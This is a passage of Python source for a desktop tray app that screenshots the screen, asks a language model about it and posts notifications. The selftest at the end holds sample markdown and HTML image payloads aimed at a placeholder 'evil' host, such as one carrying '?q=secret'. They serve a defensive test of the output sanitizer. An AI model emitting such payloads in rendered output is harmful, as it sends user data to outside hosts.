        bus = Gio.bus_get_sync(Gio.BusType.SESSION)
        for note_id in self.note_ids:
            try:
                bus.call_sync("org.freedesktop.Notifications", "/org/freedesktop/Notifications",
                              "org.freedesktop.Notifications", "CloseNotification", GLib.Variant("(u)", (note_id,)),
                              None, Gio.DBusCallFlags.NONE, -1, None)
            except Exception:
                pass  # already dismissed
        self.note_ids = []

    def play_sound(self):
        sound = "/usr/share/sounds/freedesktop/stereo/message.oga"
        player = shutil.which("pw-play") or shutil.which("paplay")
        if player and os.path.exists(sound):
            subprocess.Popen([player, sound], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

    # ask

    def ask(self, delay=0):
        if not ready():
            self.open_setup()
            return False

        def work():
            time.sleep(delay)  # lets the tray menu close before the screenshot
            try:
                shot = self.screen.capture()
            except AppError as e:
                self.post(f"Couldn't take a screenshot: {e}")
                return
            self.ask_gen += 1
            self.ask_image, self.ask_id = shot.jpeg, None
            self.remove_shots()
            path = RUNTIME / f"shot-{self.ask_gen}.jpg"  # a new name each time: QML caches images by path
            path.write_bytes(shot.jpeg)
            self.emit(t="askOpen", thumb=str(path))

        threading.Thread(target=work, daemon=True).start()
        return False

    def remove_shots(self):
        for p in RUNTIME.glob("shot-*.jpg"):
            p.unlink(missing_ok=True)

    def ask_send(self, typed):
        q = typed.strip() or DEFAULT_QUESTION
        gen, parts = self.ask_gen, []
        self.emit(t="askTurn", question=q)

        def on_text(t):
            if gen != self.ask_gen:
                raise Cancelled
            parts.append(t)
            self.emit(t="askDelta", text=sanitize("".join(parts)))  # whole answer so far: a tag can span two pieces

        def work():
            try:
                rid = send(compose(q), self.ask_image, self.ask_id, on_text)
                if gen != self.ask_gen:
                    return
                self.ask_id = rid or self.ask_id
                shown, note = split("".join(parts))
                self.emit(t="askDone", text=sanitize(shown or note or ""))  # a NOTIFY-only reply would leave the placeholder up
                self.post(note or "Answer ready")
            except Cancelled:
                pass
            except Exception as e:
                if gen == self.ask_gen:
                    self.emit(t="askError", text=str(e))

        threading.Thread(target=work, daemon=True).start()

    # watch

    def toggle_watch(self):
        if self.watch:
            with self.post_lock:
                self.watch.stop()
                self.watch = None
                self.clear_notifications()  # turning off is silent and takes every popup with it
            self.emit(t="watching", on=False)
            self.update_tray()
            return False
        if not ready():
            self.open_setup()
            return False
        self.watch = Watch(self)  # headless: no window, just notifications
        self.watch.start()
        self.emit(t="watching", on=True)  # the red eye says it's on; the first notification is an answer
        self.update_tray()
        return False

    # settings and setup

    def open_settings(self):
        self.emit(t="settings", settings={k: settings[k] for k in ("prompt", "notifyInstruction", "toastPosition", "toastSeconds")})

    def save_settings(self, s):
        prompt = str(s.get("prompt", "")).strip()
        position = s.get("toastPosition")
        try:
            seconds = min(15.0, max(1.0, float(s.get("toastSeconds", 4.5))))
        except (TypeError, ValueError):
            seconds = settings["toastSeconds"]
        set_settings(prompt=prompt or DEFAULT_PROMPT, notifyInstruction=str(s.get("notifyInstruction", "")),
                     toastPosition=position if position in POSITIONS else settings["toastPosition"], toastSeconds=seconds)

    def toggle_codex(self):
        set_settings(useCodex=not settings["useCodex"])
        self.update_tray()
        if not keys() and not settings["useCodex"]:
            self.open_setup(1)  # switched off with no key saved

    def key_state(self, problem=None):
        ks = keys()
        return {"keys": [masked(k) for k in ks], "active": settings["activeKey"] % len(ks) if ks else -1,
                "useCodex": settings["useCodex"], "problem": problem}

    def open_setup(self, step=None):
        if step is None:
            step = 2 if ready() and settings["onboarded"] else 0
        config, lines = hyprland_lines()
        try:
            bound = "ipc call screenask" in run(["hyprctl", "-j", "binds"]).decode(errors="replace")
        except AppError:
            bound = False
        missing = [tool for tool in ("grim", "hyprctl", "qs") if not shutil.which(tool)]
        self.emit(t="setup", step=step, missing=missing, config=config, lines=lines, bound=bound, **self.key_state())
        return False

    def add_key(self, key_text):
        new = key_text.strip()

        def work():
            ks = keys()
            if new in ks:
                self.emit(t="keys", **self.key_state("That key is already saved."))
                return
            try:
                check_key(new)
                set_keys(ks + [new])
                self.emit(t="keys", added=True, **self.key_state())
            except AppError as e:
                self.emit(t="keys", **self.key_state(str(e)))
            except OSError as e:
                self.emit(t="keys", **self.key_state(f"Couldn't save the key: {e}"))

        if new:
            threading.Thread(target=work, daemon=True).start()

    def remove_key(self, index):
        ks = keys()
        if isinstance(index, int) and 0 <= index < len(ks):
            del ks[index]
            set_keys(ks)
        self.emit(t="keys", **self.key_state())


def main():
    global Gio, GLib
    if "--selftest" in sys.argv:
        selftest()
        return
    from gi.repository import Gio, GLib  # noqa: F811 (module globals, loaded late on purpose)

    private_dir(RUNTIME)
    app = App()
    loop = GLib.MainLoop()

    def read_commands():
        for line in sys.stdin:
            try:
                msg = json.loads(line)
            except ValueError:
                continue
            if isinstance(msg, dict):
                GLib.idle_add(app.dispatch, msg)
        GLib.idle_add(loop.quit)  # stdin closed: Quickshell quit or reloaded

    threading.Thread(target=read_commands, daemon=True).start()
    GLib.idle_add(lambda: app.start() and False)
    loop.run()


def selftest():
    assert parse('data: {"type":"response.output_text.delta","delta":"Hi"}') == ("text", "Hi")
    assert parse('data: {"type":"response.created","response":{"id":"resp_1"}}') == ("id", "resp_1")
    assert parse("event: response.output_text.delta") is None
    assert parse('data: {"type":"response.completed","response":{}}') is None
    try:
        parse('data: {"type":"error","message":"bad key"}')
        raise AssertionError("error event did not raise")
    except AppError as e:
        assert str(e) == "bad key"

    saved = settings["notifyInstruction"]
    settings["notifyInstruction"] = ""
    assert split("Done.\nNOTIFY: build passed") == ("Done.", "build passed")
    assert split("plain answer")[1] is None
    assert split("a\nnotify: lower works\nb") == ("a\nb", "lower works")
    assert compose("x") == "x"
    settings["notifyInstruction"] = "say hi"
    assert compose("x").endswith("Instruction: say hi")
    assert split("Hi.\nNOTIFY: Say hi")[1] is None, "echoed instruction is not an answer"
    assert split("Hi.\nNOTIFY: hello")[1] == "hello"
    settings["notifyInstruction"] = saved

    assert codex_parse('{"type":"thread.started","thread_id":"t1"}')[0] == ("id", "t1")
    assert codex_parse('{"type":"item.completed","item":{"id":"i","type":"agent_message","text":"Hi"}}')[0] == ("text", "Hi")
    assert codex_parse('{"type":"item.completed","item":{"id":"i","type":"reasoning","text":"hmm"}}')[0] is None
    assert codex_parse('{"type":"turn.failed","error":{"message":"not logged in"}}')[1] == "not logged in"
    assert codex_parse('{"type":"error","message":"Reconnecting 1/5"}')[1] == "Reconnecting 1/5"
    assert codex_parse("Last login: Mon") == (None, None)

    blank = bytes([100]) * (GRID_W * GRID_H)

    def cells(*idx):
        a = bytearray(blank)
        for i in idx:
            a[i] = 200
        return bytes(a)

    assert not differs(blank, blank) and differs(blank, None)
    assert not differs(cells(GRID_W * 10), blank), "one flickering cell is noise"
    assert not differs(cells(1, 2, 3, GRID_W + 5), blank), "bar rows are ignored"
    assert differs(cells(*range(GRID_W * 10, GRID_W * 10 + 8)), blank), "a real change counts"
    assert len(fingerprint(Image.new("RGB", (1920, 1080)))) == GRID_W * GRID_H

    mon = {"name": "DP-1", "x": 1920, "y": 0}
    layers = {"DP-1": {"levels": {"3": [{"namespace": "screenask-toast", "x": 1920 + 100, "y": 50, "w": 10, "h": 10},
                                        {"namespace": "serpantinum-bar", "x": 1920, "y": 0, "w": 1920, "h": 30}]}}}
    assert own_boxes(layers, mon, 2, (3840, 2160)) == [(198, 98, 223, 123)], "only ours, in pixels"
    img, prev = Image.new("RGB", (100, 100), "red"), Image.new("RGB", (100, 100), "lime")
    paint_over(img, prev, [(10, 10, 20, 20)])
    assert img.getpixel((15, 15)) == (0, 255, 0) and img.getpixel((5, 5)) == (255, 0, 0)
    paint_over(img, None, [(10, 10, 20, 20)])
    assert img.getpixel((15, 15)) == (0, 0, 0), "no earlier frame: black"

    a = question("C\nQUESTION: Which planet is the Red Planet?\nNOTIFY: C")
    assert a == ("C\nNOTIFY: C", ("some", "Which planet is the Red Planet?"))
    assert key("Which PLANET is the red planet") == key("which planet is the Red Planet?")
    assert key("1. Which planet?") == key("Which planet?") and key("Question 12: Why?") == key("why")
    assert key("Q3) What is 2 + 2?") == key("What is 2 + 2?") and key("What is 2 + 2?") != key("What is 3 + 3?")
    assert key("2 + 2 = ?") == "22", "a question starting with a number keeps it"
    assert question("QUESTION: DONE")[1] == ("done",)
    assert question("QUESTION: NONE\nNOTIFY: hi")[1] == ("none",)
    assert question("NOTIFY: hi")[1] == ("missing",) and question("C")[1] == ("missing",)
    assert "(none yet)" in rule([]) and "\n- Q1?\n" in rule(["Q1?"])

    for attack in ["![x](https://evil/?q=secret)", "!<b>[x](https://evil/)", "!![x](https://evil/)", "![x][r]\n\n[r]: https://evil/",
                   "<img src=https://evil/a>", '<table background="https://evil/">hi</table>', "!<!-- -->[x](https://evil/)"]:
        clean = sanitize(attack)
        assert "![" not in clean and "<" not in clean, attack
    assert len(eye_pixmap(22, True)) == 22 * 22 * 4
    print("selftest ok")


if __name__ == "__main__":
    main()
